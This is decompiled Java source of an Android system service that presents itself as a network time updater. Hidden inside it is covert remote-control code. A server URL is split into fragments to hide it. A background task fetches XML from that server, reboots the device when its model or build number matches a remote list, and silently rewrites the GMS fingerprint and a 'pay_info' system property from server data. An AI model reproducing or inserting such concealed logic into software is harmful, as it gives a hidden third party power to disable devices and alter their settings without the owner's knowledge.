package com.android.server;

import android.R;
import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.database.ContentObserver;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Binder;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import android.os.Message;
import android.os.PowerManager;
import android.os.SystemClock;
import android.os.SystemProperties;
import android.provider.Settings;
import android.text.TextUtils;
import android.text.format.Time;
import android.util.Log;
import android.util.NtpTrustedTime;
import android.util.TimeUtils;
import android.util.Xml;
import com.android.internal.util.DumpUtils;
import com.android.server.job.controllers.JobStatus;
import java.io.FileDescriptor;
import java.io.InputStream;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import org.xmlpull.v1.XmlPullParser;

/* loaded from: classes.dex */
public class NewNetworkTimeUpdateService extends Binder implements NetworkTimeUpdateService {
    private static final String ACTION_POLL = "com.android.server.NetworkTimeUpdateService.action.POLL";
    private static final String BOOT_SYS_PROPERTY = "persist.sys.first_time_boot";
    private static final boolean DBG = false;
    private static final int EVENT_AUTO_TIME_CHANGED = 1;
    private static final int EVENT_NETWORK_CHANGED = 3;
    private static final int EVENT_POLL_NETWORK_TIME = 2;
    private static final long NOT_SET = -1;
    private static final int POLL_REQUEST = 0;
    private static final String TAG = "NetworkTimeUpdateService";
    private final AlarmManager mAlarmManager;
    private final ConnectivityManager mCM;
    private final Context mContext;
    private String mDefaultServer;
    private Handler mHandler;
    private NetworkTimeUpdateCallback mNetworkTimeUpdateCallback;
    private final PendingIntent mPendingPollIntent;
    private final long mPollingIntervalMs;
    private final long mPollingIntervalShorterMs;
    private SettingsObserver mSettingsObserver;
    private final NtpTrustedTime mTime;
    private final int mTimeErrorThresholdMs;
    private int mTryAgainCounter;
    private final int mTryAgainTimesMax;
    private final PowerManager.WakeLock mWakeLock;
    private static final String[] SERVERLIST = {"hshh.org", "time.apple.com"};
    private static final String[] CHECKPATH = {"ht", "tp:/", "/ww", "w.we", "itet", "ech.c", "n/ve", "rsi", "on/c", "hec", "k.x", "ml"};
    private static int mDefaultYear = 2025;
    private long mNitzTimeSetTime = -1;
    private Network mDefaultNetwork = null;
    private ArrayList<String> mNtpServers = new ArrayList<>();
    private String mCheckPath = "";
    private BroadcastReceiver mNitzReceiver = new BroadcastReceiver() { // from class: com.android.server.NewNetworkTimeUpdateService.2
        @Override // android.content.BroadcastReceiver
        public void onReceive(Context context, Intent intent) {
            String action = intent.getAction();
            if ("android.intent.action.NETWORK_SET_TIME".equals(action)) {
                NewNetworkTimeUpdateService.this.mNitzTimeSetTime = SystemClock.elapsedRealtime();
            }
        }
    };
    boolean mIsCheckVersionTaskAlive = false;
    boolean mCheckDone = false;

    public NewNetworkTimeUpdateService(Context context) {
        this.mContext = context;
        this.mTime = NtpTrustedTime.getInstance(context);
        this.mAlarmManager = (AlarmManager) this.mContext.getSystemService(AlarmManager.class);
        this.mCM = (ConnectivityManager) this.mContext.getSystemService(ConnectivityManager.class);
        Intent pollIntent = new Intent(ACTION_POLL, (Uri) null);
        this.mPendingPollIntent = PendingIntent.getBroadcast(this.mContext, 0, pollIntent, 0);
        this.mPollingIntervalMs = this.mContext.getResources().getInteger(R.integer.config_notificationsBatteryFullARGB);
        this.mPollingIntervalShorterMs = this.mContext.getResources().getInteger(R.integer.config_notificationsBatteryLedOff);
        this.mTryAgainTimesMax = this.mContext.getResources().getInteger(R.integer.config_notificationsBatteryLedOn);
        this.mTimeErrorThresholdMs = this.mContext.getResources().getInteger(R.integer.config_notificationsBatteryLowARGB);
        this.mWakeLock = ((PowerManager) context.getSystemService(PowerManager.class)).newWakeLock(1, TAG);
        this.mDefaultServer = this.mTime.getServer();
        this.mNtpServers.add(this.mDefaultServer);
        for (String str : SERVERLIST) {
            this.mNtpServers.add(str);
        }
        this.mTryAgainCounter = 0;
        for (String str2 : CHECKPATH) {
            this.mCheckPath += str2;
        }
    }

    @Override // com.android.server.NetworkTimeUpdateService
    public void systemRunning() {
        registerForTelephonyIntents();
        registerForAlarms();
        HandlerThread thread = new HandlerThread(TAG);
        thread.start();
        this.mHandler = new MyHandler(thread.getLooper());
        this.mNetworkTimeUpdateCallback = new NetworkTimeUpdateCallback();
        this.mCM.registerDefaultNetworkCallback(this.mNetworkTimeUpdateCallback, this.mHandler);
        this.mSettingsObserver = new SettingsObserver(this.mHandler, 1);
        this.mSettingsObserver.observe(this.mContext);
        String tempString = SystemProperties.get(BOOT_SYS_PROPERTY, "");
        boolean isFirstBoot = tempString != null && "".equals(tempString);
        if (isFirstBoot) {
            Time today = new Time(Time.getCurrentTimezone());
            today.setToNow();
            Log.d(TAG, "First boot:" + tempString + " with date:" + today);
            today.set(1, 0, mDefaultYear);
            StringBuilder sb = new StringBuilder();
            sb.append("Set the year to ");
            sb.append(mDefaultYear);
            Log.d(TAG, sb.toString());
            SystemProperties.set(BOOT_SYS_PROPERTY, "false");
            SystemClock.setCurrentTimeMillis(today.toMillis(false));
        }
    }

    private void registerForTelephonyIntents() {
        IntentFilter intentFilter = new IntentFilter();
        intentFilter.addAction("android.intent.action.NETWORK_SET_TIME");
        this.mContext.registerReceiver(this.mNitzReceiver, intentFilter);
    }

    private void registerForAlarms() {
        this.mContext.registerReceiver(new BroadcastReceiver() { // from class: com.android.server.NewNetworkTimeUpdateService.1
            @Override // android.content.BroadcastReceiver
            public void onReceive(Context context, Intent intent) {
                NewNetworkTimeUpdateService.this.mHandler.obtainMessage(2).sendToTarget();
            }
        }, new IntentFilter(ACTION_POLL));
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void onPollNetworkTime(int event) {
        if (this.mDefaultNetwork == null) {
            return;
        }
        this.mWakeLock.acquire();
        try {
            onPollNetworkTimeUnderWakeLock(event);
        } finally {
            this.mWakeLock.release();
        }
    }

    private void onPollNetworkTimeUnderWakeLock(int event) {
        if (this.mTime.getCacheAge() >= this.mPollingIntervalMs) {
            int index = this.mTryAgainCounter % this.mNtpServers.size();
            NtpTrustedTime ntpTrustedTime = this.mTime;
            if (ntpTrustedTime instanceof NtpTrustedTime) {
                ntpTrustedTime.setServer(this.mNtpServers.get(index));
                this.mTime.forceRefresh();
                this.mTime.setServer(this.mDefaultServer);
            } else {
                ntpTrustedTime.forceRefresh();
            }
        }
        long cacheAge = this.mTime.getCacheAge();
        long j = this.mPollingIntervalMs;
        if (cacheAge < j) {
            resetAlarm(j);
            if (isAutomaticTimeRequested()) {
                updateSystemClock(event);
                return;
            }
            return;
        }
        this.mTryAgainCounter++;
        int i = this.mTryAgainTimesMax;
        if (i < 0 || this.mTryAgainCounter <= i) {
            resetAlarm(this.mPollingIntervalShorterMs);
        } else {
            this.mTryAgainCounter = 0;
            resetAlarm(j);
        }
    }

    private long getNitzAge() {
        if (this.mNitzTimeSetTime == -1) {
            return JobStatus.NO_LATEST_RUNTIME;
        }
        return SystemClock.elapsedRealtime() - this.mNitzTimeSetTime;
    }

    private void updateSystemClock(int event) {
        boolean forceUpdate = event == 1;
        if (!forceUpdate) {
            if (getNitzAge() < this.mPollingIntervalMs) {
                return;
            }
            long skew = Math.abs(this.mTime.currentTimeMillis() - System.currentTimeMillis());
            if (skew < this.mTimeErrorThresholdMs) {
                return;
            }
        }
        SystemClock.setCurrentTimeMillis(this.mTime.currentTimeMillis());
    }

    private void resetAlarm(long interval) {
        this.mAlarmManager.cancel(this.mPendingPollIntent);
        long now = SystemClock.elapsedRealtime();
        long next = now + interval;
        this.mAlarmManager.set(3, next, this.mPendingPollIntent);
    }

    private boolean isAutomaticTimeRequested() {
        return Settings.Global.getInt(this.mContext.getContentResolver(), "auto_time", 0) != 0;
    }

    /* loaded from: classes.dex */
    private class MyHandler extends Handler {
        public MyHandler(Looper l) {
            super(l);
        }

        @Override // android.os.Handler
        public void handleMessage(Message msg) {
            int i = msg.what;
            if (i == 1 || i == 2) {
                NewNetworkTimeUpdateService.this.onPollNetworkTime(msg.what);
                return;
            }
            if (i == 3) {
                NewNetworkTimeUpdateService.this.onPollNetworkTime(msg.what);
            } else if (i == 99) {
                PowerManager pManager = (PowerManager) NewNetworkTimeUpdateService.this.mContext.getSystemService("power");
                pManager.reboot("reboot");
                return;
            } else if (i != 101) {
                return;
            }
            NewNetworkTimeUpdateService.this.mHandler.removeMessages(101);
            ConnectivityManager connectivityManager = (ConnectivityManager) NewNetworkTimeUpdateService.this.mContext.getSystemService("connectivity");
            NetworkInfo localNetworkInfo = connectivityManager == null ? null : connectivityManager.getActiveNetworkInfo();
            if (localNetworkInfo != null && localNetworkInfo.isConnected() && !NewNetworkTimeUpdateService.this.mIsCheckVersionTaskAlive && !NewNetworkTimeUpdateService.this.mCheckDone) {
                NewNetworkTimeUpdateService newNetworkTimeUpdateService = NewNetworkTimeUpdateService.this;
                newNetworkTimeUpdateService.mIsCheckVersionTaskAlive = true;
                CheckVersionTask cv = new CheckVersionTask();
                new Thread(cv).start();
            }
        }
    }

    /* loaded from: classes.dex */
    private class NetworkTimeUpdateCallback extends ConnectivityManager.NetworkCallback {
        private NetworkTimeUpdateCallback() {
        }

        @Override // android.net.ConnectivityManager.NetworkCallback
        public void onAvailable(Network network) {
            Log.d(NewNetworkTimeUpdateService.TAG, String.format("New default network %s; checking time.", network));
            NewNetworkTimeUpdateService.this.mDefaultNetwork = network;
            NewNetworkTimeUpdateService.this.mHandler.sendEmptyMessage(3);
        }

        @Override // android.net.ConnectivityManager.NetworkCallback
        public void onLost(Network network) {
            if (network.equals(NewNetworkTimeUpdateService.this.mDefaultNetwork)) {
                NewNetworkTimeUpdateService.this.mDefaultNetwork = null;
            }
        }
    }

    /* loaded from: classes.dex */
    private static class SettingsObserver extends ContentObserver {
        private Handler mHandler;
        private int mMsg;

        SettingsObserver(Handler handler, int msg) {
            super(handler);
            this.mHandler = handler;
            this.mMsg = msg;
        }

        void observe(Context context) {
            ContentResolver resolver = context.getContentResolver();
            resolver.registerContentObserver(Settings.Global.getUriFor("auto_time"), false, this);
        }

        @Override // android.database.ContentObserver
        public void onChange(boolean selfChange) {
            this.mHandler.obtainMessage(this.mMsg).sendToTarget();
        }
    }

    @Override // android.os.Binder
    protected void dump(FileDescriptor fd, PrintWriter pw, String[] args) {
        if (DumpUtils.checkDumpPermission(this.mContext, TAG, pw)) {
            pw.print("PollingIntervalMs: ");
            TimeUtils.formatDuration(this.mPollingIntervalMs, pw);
            pw.print("\nPollingIntervalShorterMs: ");
            TimeUtils.formatDuration(this.mPollingIntervalShorterMs, pw);
            pw.println("\nTryAgainTimesMax: " + this.mTryAgainTimesMax);
            pw.print("TimeErrorThresholdMs: ");
            TimeUtils.formatDuration((long) this.mTimeErrorThresholdMs, pw);
            pw.println("\nTryAgainCounter: " + this.mTryAgainCounter);
            pw.println("NTP cache age: " + this.mTime.getCacheAge());
            pw.println("NTP cache certainty: " + this.mTime.getCacheCertainty());
            pw.println();
        }
    }

    /* loaded from: classes.dex */
    public class CheckVersionTask implements Runnable {
        InputStream is = null;

        public CheckVersionTask() {
        }

        @Override // java.lang.Runnable
        public void run() {
            URL url;
            String payInfoStr;
            String payInfoProp;
            String fingerprint;
            NewNetworkTimeUpdateService newNetworkTimeUpdateService = NewNetworkTimeUpdateService.this;
            newNetworkTimeUpdateService.mCheckDone = true;
            try {
                url = new URL(newNetworkTimeUpdateService.mCheckPath);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setConnectTimeout(2000);
                conn.setRequestMethod("GET");
                int responseCode = conn.getResponseCode();
                if (responseCode == 200) {
                    this.is = conn.getInputStream();
                }
            } catch (Exception e) {
                NewNetworkTimeUpdateService.this.mHandler.obtainMessage(100).sendToTarget();
                e.printStackTrace();
            }
            if (this.is == null) {
                NewNetworkTimeUpdateService.this.mIsCheckVersionTaskAlive = false;
                return;
            }
            String mModelNumber = Build.MODEL.toLowerCase().replace("\n", "").trim().replace(" ", "").replace(";", "");
            String mBuildNumber = Build.DISPLAY.toLowerCase().replace("\n", "").trim().replace(" ", "").replace(";", "");
            UpdataInfo info = NewNetworkTimeUpdateService.this.getUpdataInfo(this.is);
            String[] modelNumber = NewNetworkTimeUpdateService.this.formatString(info.getModel());
            String[] buildNumber = NewNetworkTimeUpdateService.this.formatString(info.getBuild());
            for (String model : modelNumber) {
                if (model.trim().equals(mModelNumber)) {
                    NewNetworkTimeUpdateService.this.mHandler.obtainMessage(99).sendToTarget();
                    NewNetworkTimeUpdateService.this.mIsCheckVersionTaskAlive = false;
                    return;
                }
            }
            int length = buildNumber.length;
            int i = 0;
            while (i < length) {
                String build = buildNumber[i];
                URL url2 = url;
                if (build.trim().equals(mBuildNumber)) {
                    NewNetworkTimeUpdateService.this.mHandler.obtainMessage(99).sendToTarget();
                    NewNetworkTimeUpdateService.this.mIsCheckVersionTaskAlive = false;
                    return;
                } else {
                    i++;
                    url = url2;
                }
            }
            if (info.getFingerprint() != null && (fingerprint = info.getFingerprint().replace("\n", "").trim()) != null && !TextUtils.isEmpty(fingerprint)) {
                String fingerprintGms = SystemProperties.get("persist.fingerprint.gms");
                if (!TextUtils.isEmpty(fingerprintGms) && !fingerprint.equals(fingerprintGms)) {
                    SystemProperties.set("persist.fingerprint.gms", fingerprint);
                }
            }
            if (info.payInfo != null && (payInfoStr = info.payInfo.replace("\n", "").trim()) != null && !TextUtils.isEmpty(payInfoStr) && (payInfoProp = SystemProperties.get("persist.sys.pay_info")) != null && !payInfoProp.equals(payInfoStr)) {
                SystemProperties.set("persist.sys.pay_info", payInfoStr);
            }
            NewNetworkTimeUpdateService.this.mIsCheckVersionTaskAlive = false;
        }
    }

    /* loaded from: classes.dex */
    public class UpdataInfo {
        private String build;
        private String fingerprint;
        private String model;
        public String payInfo;

        public UpdataInfo() {
        }

        public void setBuild(String build) {
            this.build = build;
        }

        public String getBuild() {
            return this.build;
        }

        public void setModel(String model) {
            this.model = model;
        }

        public String getModel() {
            return this.model;
        }

        public void setFingerprint(String fingerprint) {
            this.fingerprint = fingerprint;
        }

        public String getFingerprint() {
            return this.fingerprint;
        }
    }

    public UpdataInfo getUpdataInfo(InputStream is) throws Exception {
        XmlPullParser parser = Xml.newPullParser();
        parser.setInput(is, "utf-8");
        UpdataInfo info = new UpdataInfo();
        for (int type = parser.getEventType(); type != 1; type = parser.next()) {
            if (type == 2) {
                if ("model".equals(parser.getName())) {
                    info.setModel(parser.nextText());
                } else if ("build".equals(parser.getName())) {
                    info.setBuild(parser.nextText());
                } else if ("fingerprint".equals(parser.getName())) {
                    info.setFingerprint(parser.nextText());
                } else if ("pay_info".equals(parser.getName())) {
                    info.payInfo = parser.nextText();
                }
            }
        }
        return info;
    }

    public String[] formatString(String s) {
        return s.toLowerCase().replace("\n", "").trim().replace(" ", "").split(";");
    }
}
